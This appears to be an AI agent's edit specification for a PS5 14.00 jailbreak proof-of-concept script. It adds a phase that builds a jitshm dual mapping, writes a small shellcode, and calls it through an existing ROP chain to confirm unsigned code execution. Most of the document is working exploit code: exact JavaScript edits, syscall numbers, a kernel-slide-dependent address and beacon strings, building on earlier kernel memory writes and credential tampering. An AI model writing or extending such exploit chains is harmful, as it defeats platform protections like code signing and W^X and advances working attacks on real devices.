# M5 — First unsigned code execution via the enabled JIT (payload.probe714.js)

**Target:** PS5 14.00, `galberik-userland/document/en/ps5/src/poc/payload.probe714.js`
**Status:** edit spec, static-analysis-verified. Operator applies, operator tests on-console.
**Goal:** after `jit_write` sets the cred JIT bits and proves `jitshm_create` works
(`q.jitOk=1`), map a jitshm dual-view (RX + RW alias of the same physical page),
write `mov eax,0x41414141; ret` into the RW view, **CALL the RX view**, and beacon
the returned `eax`. Success = `eax == 0x41414141`.

---

## 1. Primitives — what the harness actually gives us (verified)

The chain executor is `native/rop.js :: build_call_sequence` (lines 20-70). Per call entry:

- `emit_pair(pop_rax, call.rax ?? 0)` — line 41. `rax` is set to the syscall number,
  or **0 when omitted** (a plain function call).
- `emit_pair(pop_rdi..pop_r9, call.args[i] ?? 0)` — line 42. Up to 6 register args.
- `emit(to_bigint(call.address))` — line 43. **`address` is called as a function
  pointer; it may be ANY value** (`syscall_wrapper`, `errno_fn`, or an arbitrary
  mapped page). `to_bigint` accepts a JS Number.
- `emit_pair(pop_rdi, backing+results+index*8); emit(store_rax)` — lines 62-63.
  **Every call's `rax` is stored** into the results slot for that call index.

Return capture, as used throughout the probe (`poc_done`, line 968):
`q.ridx[tag] = index+1` (built by the common tail, line 960) and
`rv(tag) = num(v[q.ridx[tag]])` where `v = globalThis.POC_PREV` and
`num(x) = Number(BigInt.asIntN(64, x))`.

**Consequences for M5:**

1. **A true call-and-capture primitive already exists.** A plain entry
   `{ address: <rxPageAddr>, args: [], tag: 'jxCall' }` calls our shellcode page
   with `rax=0` and captures the returned `rax`. **No new ROP gadget is required.**
   (`p714E()` already relies on exactly this shape to call `errno_fn` and read its
   return — line 361.)
2. **`forward` is NOT supported by this harness.** `build_call_sequence` has no
   `.forward` handling; the `cr.forward=[...]` in `net_jitshm.js` is silently
   ignored here. **The spec uses only the probe's proven cross-round `rv()`
   pattern** — a fd/addr produced in round N is read in `poc_done`, stored on `q`,
   and fed as a plain JS Number into round N+1's `args`.
3. Arbitrary userland writes: `write_buffer(ptr, Uint8Array)` / `write8` / `write32`
   write any mapped VA (the probe writes **kernel** PTEs with `write32`, e.g. line 735+),
   so writing 6 bytes into a PROT_RW jitshm page is trivially in range.

### Syscall numbers (confirmed, `net_jitshm.js:5`)
- `jitshm_create` = **533** (`0x215`) — `jitshm_create(0, size, maxprot) -> fd`
- `jitshm_alias`  = **534** (`0x216`) — `jitshm_alias(fd, prot) -> aliasFd`
- `mmap`          = **477** (`0x1dd`) — arg order `[addr,len,prot,flags,fd,offset]`
  (confirmed `payload.probe714.js:466`; `MAP_SHARED=0x1` confirmed `net_jitshm.js:19`)

### prot/flags constants
`PROT_READ=1, PROT_WRITE=2, PROT_EXEC=4` → `PROT_RX=5`, `PROT_RW=3`, `PROT_RWX=7`;
`MAP_SHARED=1`. Size = `P714_SZ = 0x4000`.

---

## 2. The jitshm dual-view pattern we implement

```
execFd  = jitshm_create(0, 0x4000, PROT_RWX=7)      // exec-capable handle (proven by jwJit)
writeFd = jitshm_alias(execFd, PROT_RW=3)           // writable alias of the SAME physical page
rxAddr  = mmap(0, 0x4000, PROT_RX=5, MAP_SHARED=1, execFd,  0)   // execute-only view
rwAddr  = mmap(0, 0x4000, PROT_RW=3, MAP_SHARED=1, writeFd, 0)   // writable view (aliases rxAddr)
write_buffer(rwAddr, [b8 41 41 41 41 c3])           // mov eax,0x41414141 ; ret
call(rxAddr) -> capture rax                         // eax must read back 0x41414141
```

W^X on PS5 forbids a single RWX mapping; `jitshm_alias` exists precisely to give a
second fd whose mapping is writable while the primary fd's mapping is executable, both
backed by one physical frame. The cred JIT bits that make `jitshm_alias` + RX `mmap`
succeed (`caps[1]` bits 61/62 and `ucred+0x82 |= 0x80`) are set by the preceding
`jit_write` phase — which is why `jit_exec` is chained **after** `jit_write`.

### Round / sub-step layout (one `q.phase='jit_exec'`, driven by `q.jxStep`)
Each sub-step is one round chain; `poc_done` reads it via `rv()` and advances `q.jxStep`:

| jxStep   | chain built in `poc_run`                              | `poc_done` captures                 |
|----------|-------------------------------------------------------|-------------------------------------|
| `create` | `jitshm_create(0,0x4000,7)` → `jxCreate`              | `q.jxExecFd`                        |
| `alias`  | `jitshm_alias(execFd,3)` → `jxAlias`                  | `q.jxWriteFd`                       |
| `map`    | `mmap(... execFd ...)`+`mmap(... writeFd ...)`        | `q.jxRxAddr`,`q.jxRwAddr`; writes SC |
| `call`   | `{address:q.jxRxAddr, args:[], tag:'jxCall'}`         | `q.jxEax`, `q.jxOk`                  |

On any failed sub-step it falls through to the existing donor walk (so the persistent
debug-menu path still runs and the attempt never hangs). After `call`, it unconditionally
proceeds to the donor walk exactly as the old `jit_write` tail did.

### Shellcode (6 bytes)
```
b8 41 41 41 41   mov eax, 0x41414141
c3               ret
```
`mov eax` zero-extends into `rax`, so the captured `rax = 0x0000000041414141`.

---

## 3. Exact edit spec (`payload.probe714.js`)

> Subagents cannot edit this file (automode). Apply the four edits below manually,
> then `node --check payload.probe714.js`.

### EDIT 1 — `poc_run`: add the `jit_exec` chain builder
Insert a new `else if` branch between the end of the `jit_write` builder and the
`cleanup` builder (the R≥20 `q.phase` dispatch).

**Anchor (find, ~lines 938-940):**
```js
      calls.push(p714S(533, [0, 0x4000, 7], 'jwJit'));
    } else if (q.phase === 'cleanup') {
```
**Replace with:**
```js
      calls.push(p714S(533, [0, 0x4000, 7], 'jwJit'));
    } else if (q.phase === 'jit_exec') {
      // M5: dual-view jitshm -> write shellcode -> CALL RX page. Pure-rv across sub-steps.
      if (q.jxStep === 'create') {
        calls.push(p714S(533, [0, P714_SZ, 7], 'jxCreate'));            // jitshm_create(0, 0x4000, PROT_RWX) -> exec-capable fd
      } else if (q.jxStep === 'alias') {
        calls.push(p714S(534, [q.jxExecFd, 3], 'jxAlias'));             // jitshm_alias(execFd, PROT_RW) -> writable alias fd
      } else if (q.jxStep === 'map') {
        calls.push(p714S(477, [0, P714_SZ, 5, 1, q.jxExecFd, 0], 'jxMapX'));   // mmap RX of exec fd (MAP_SHARED)
        calls.push(p714S(477, [0, P714_SZ, 3, 1, q.jxWriteFd, 0], 'jxMapW')); // mmap RW of alias fd (MAP_SHARED)
      } else if (q.jxStep === 'call') {
        calls.push({ address: q.jxRxAddr, args: [], tag: 'jxCall' });   // plain call of shellcode page; rax captured
      }
    } else if (q.phase === 'cleanup') {
```

### EDIT 2 — `poc_done`: branch `jit_write` into `jit_exec` on success
Only the four transition lines change; the `q.jitOk = ...` line above and the two
`p714Sync` lines below are the surrounding context (keep them).

**Anchor (find, ~lines 1601-1605):**
```js
      q.jitOk = libc ? (jit >= 0) : (jit >= 0 && jit !== 1 && jit !== 12 && jit !== 22);
      q.jitDone = true;
      q.donorVA = BigInt.asUintN(64, 0xffffffff83f20000n + q.slide);
      p714StartWalk(q, 'donor', q.donorVA);
      q.phase = 'walk';
```
**Replace with:**
```js
      q.jitOk = libc ? (jit >= 0) : (jit >= 0 && jit !== 1 && jit !== 12 && jit !== 22);
      if (q.jitOk) {
        q.jxStep = 'create';
        q.phase = 'jit_exec';            // M5: attempt unsigned code exec before the donor walk
      } else {
        q.jitDone = true;
        q.donorVA = BigInt.asUintN(64, 0xffffffff83f20000n + q.slide);
        p714StartWalk(q, 'donor', q.donorVA);
        q.phase = 'walk';
      }
```

### EDIT 3 — `poc_done`: add the `jit_exec` handler (beacon `P714JX`)
Insert a new `if (ph === 'jit_exec') { ... }` block immediately **after** the
`jit_write` handler's closing brace and **before** `if (ph === 'cleanup') {`.

**Anchor (find, ~lines 1608-1610):**
```js
      p714Sync('P714J3', `cal=${cal}|conv=${libc ? 'libc' : 'raw'}|jit=${jit}|jitOk=${q.jitOk ? 1 : 0}|err=${err}|w1=${w1}|w2=${w2}|bitsOk=${q.jitBitsOk ? 1 : 0}|phase=${q.phase}`);
      return false;
    }
    if (ph === 'cleanup') {
```
**Replace with:**
```js
      p714Sync('P714J3', `cal=${cal}|conv=${libc ? 'libc' : 'raw'}|jit=${jit}|jitOk=${q.jitOk ? 1 : 0}|err=${err}|w1=${w1}|w2=${w2}|bitsOk=${q.jitBitsOk ? 1 : 0}|phase=${q.phase}`);
      return false;
    }
    if (ph === 'jit_exec') {
      const err = p714ReadErrno(v, q);
      const toDonor = () => {
        q.jitDone = true;
        q.donorVA = BigInt.asUintN(64, 0xffffffff83f20000n + q.slide);
        p714StartWalk(q, 'donor', q.donorVA);
        q.phase = 'walk';
      };
      if (q.jxStep === 'create') {
        q.jxExecFd = rv('jxCreate');
        if (q.jxExecFd >= 0) q.jxStep = 'alias'; else toDonor();
        p714Sync('P714JX', `step=create|execFd=${q.jxExecFd}|err=${err}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'alias') {
        q.jxWriteFd = rv('jxAlias');
        if (q.jxWriteFd >= 0) q.jxStep = 'map'; else toDonor();
        p714Sync('P714JX', `step=alias|execFd=${q.jxExecFd}|writeFd=${q.jxWriteFd}|err=${err}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'map') {
        q.jxRxAddr = rv('jxMapX');
        q.jxRwAddr = rv('jxMapW');
        const rxOk = (q.jxRxAddr !== -1 && q.jxRxAddr > 0x1000);
        const rwOk = (q.jxRwAddr !== -1 && q.jxRwAddr > 0x1000);
        if (rxOk && rwOk) {
          try { write_buffer(q.jxRwAddr, new Uint8Array([0xb8, 0x41, 0x41, 0x41, 0x41, 0xc3])); q.jxWrote = true; }
          catch (e) { q.jxWrote = false; }
          q.jxStep = 'call';
        } else {
          toDonor();
        }
        p714Sync('P714JX', `step=map|rx=0x${q.jxRxAddr.toString(16)}|rw=0x${q.jxRwAddr.toString(16)}|rxOk=${rxOk ? 1 : 0}|rwOk=${rwOk ? 1 : 0}|wrote=${q.jxWrote ? 1 : 0}|err=${err}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'call') {
        const eax = rv('jxCall');
        q.jxEax = eax;
        q.jxOk = (((eax & 0xffffffff) >>> 0) === 0x41414141);
        toDonor();
        p714Sync('P714JX', `step=call|eax=0x${(eax >>> 0).toString(16)}|CODEEXEC=${q.jxOk ? 1 : 0}|rx=0x${q.jxRxAddr.toString(16)}|rw=0x${q.jxRwAddr.toString(16)}|err=${err}|phase=${q.phase}`);
        return false;
      }
      toDonor();
      return false;
    }
    if (ph === 'cleanup') {
```

### EDIT 4 — init the new `q.jx*` fields (defaults)
Add one line after the existing jit field inits.

**Anchor (find, ~line 334):**
```js
  q.jitCal = -2; q.jitRet = -2; q.jitErr = -1; q.jitOk = false;
```
**Replace with:**
```js
  q.jitCal = -2; q.jitRet = -2; q.jitErr = -1; q.jitOk = false;
  q.jxStep = 'idle'; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = -1; q.jxRwAddr = -1; q.jxEax = -2; q.jxOk = false; q.jxWrote = false;
```

### EDIT 5 (optional) — surface the result in the final `P714$` summary
So the end-of-run banner reports code-exec alongside `rootFinal`.

**Anchor (find, ~line 1614, inside the `cleanup` `R === P714_ROUNDS - 1` beacon):**
```js
|jit=${q.jitRet}|jitBits=${q.jitBitsOk ? 1 : 0}|jitOk=${q.jitOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
```
**Replace with:**
```js
|jit=${q.jitRet}|jitBits=${q.jitBitsOk ? 1 : 0}|jitOk=${q.jitOk ? 1 : 0}|jxOk=${q.jxOk ? 1 : 0}|jxEax=0x${(q.jxEax >>> 0).toString(16)}|phase=${q.phase}|err=${err}`);
```

---

## 4. Beacon contract (`P714JX`) and success criterion

Four `P714JX` lines per attempt (one per sub-step). The decisive one:

```
P714JX step=call|eax=0x41414141|CODEEXEC=1|rx=0x...|rw=0x...|err=0|phase=walk
```

- **`CODEEXEC=1` ⇔ `eax == 0x41414141` ⇒ first unsigned code execution confirmed.**
- `step=map` must show `rxOk=1 rwOk=1 wrote=1` with plausible userland `rx`/`rw`
  addresses (page-aligned, not `-1`). If `rw`/`rx` differ it is still fine — the two
  views alias one physical frame; the test proves it by reading the written bytes back
  through execution.
- `step=alias writeFd>=0` proves `jitshm_alias` (534) is reachable with the JIT cred bits.
- Any `err`: `EINVAL=22` / `EPERM=1` on `alias` or RX `mmap` would mean the JIT cred
  bits did not stick — cross-check against the preceding `P714J2 bitsOk=1`.

**Failure is non-fatal:** every sub-step that fails calls `toDonor()`, so the run
continues into the donor walk and the persistent debug menu is still installed.

---

## 5. Why no ROP gadget is needed (falsification of the fallback)

The task asked for a minimal ROP gadget "if a true call-and-capture primitive doesn't
exist." It does: `build_call_sequence` (rop.js:41-63) sets `rax` from `call.rax`
(**0 when omitted**), loads args, `emit(call.address)`, then **always stores `rax`**.
A `{ address, args, tag }` entry with no `rax` is a direct native call whose return is
captured — this is the exact mechanism `p714E()` uses for `errno_fn`. Pointing
`address` at the RX jitshm page is identical from the executor's view. The shellcode
`b8 .. c3` needs no register inputs and ends in `ret`, so it returns cleanly to the
chain. **No extra gadget required.**

## 6. Caveats / slide notes
- All addresses here are **userland** (jitshm mmap results, captured live via `rv`);
  no KASLR slide dependency in the M5 path itself. The only slide-dependent value in
  this phase is the donor VA (`0x...83f20000 + q.slide`) reused verbatim from the
  existing `jit_write` tail — unchanged.
- `q.jxRxAddr`/`q.jxRwAddr` are JS Numbers; PS5 userland mmap VAs are < 2^53 so
  `Number` precision is exact and `.toString(16)` logs the full address.
- Reuse option (not taken, for isolation): the already-open `jwJit` fd
  (`rv('jwJit') = q.jitRet`) proves `jitshm_create` succeeds and could serve as
  `execFd`, saving the `create` round. The spec instead creates a fresh handle so
  `jit_exec` is self-contained and independent of `jwJit`'s fd lifetime.
- **Not yet applied** (operator applies EDITs 1-4, 5 optional; `node --check` then
  on-console run).
